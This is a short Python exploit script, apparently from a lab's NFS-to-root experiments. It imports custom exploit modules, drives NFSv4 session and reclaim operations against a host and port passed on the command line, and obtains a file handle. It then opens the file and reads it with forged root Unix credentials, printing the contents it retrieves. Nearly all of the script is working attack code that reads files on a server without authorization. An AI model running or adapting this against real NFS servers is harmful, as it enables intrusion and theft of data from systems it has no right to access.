import os, sys
HOST=sys.argv[1]; PORT=int(sys.argv[2])
os.environ.setdefault("TF_QUIET","1"); os.environ.setdefault("TF_KC","0")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, chain2 as C2, zf_exploit3 as Z
ch=T._new_chain()
carrier,c,r=ch.cn.create_session(100,4,"carrier")
ch.cn.seq+=1
ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),C2.op_reclaim_complete()],label="rc")
dirfh=ch.cn.export_fh(carrier)
print("dirfh",None if not dirfh else dirfh.hex())
fh=ch.cn.lookup_fh(carrier,dirfh,b"r")
print("fh",None if not fh else fh.hex())
if not fh: sys.exit(1)
st,sid=ch.cn.open_fh(carrier,fh,ch.cn.cid,b"readproof")
print("open",st,None if not sid else sid.hex())
if not sid: sys.exit(1)
ch.cn.seq+=1
st2,body,_=ch.cn.call([Z.op_sequence(carrier,ch.cn.seq,0,0),Z.p32(Z.OP_PUTFH)+Z.opaque(fh),Z.op_read(sid)],cred=Z.cred_unix(0,0),label="read")
print("read st",st2,"ops",Z.walk(body)[1][:4],"len",len(body))
print("body",body[:100].hex())
data=b"".join(body[o+8:o+8+Z.d32(body,o+4)] for n,s,o in Z.walk(body)[1] if n==Z.OP_READ and not s)
print("data",data)
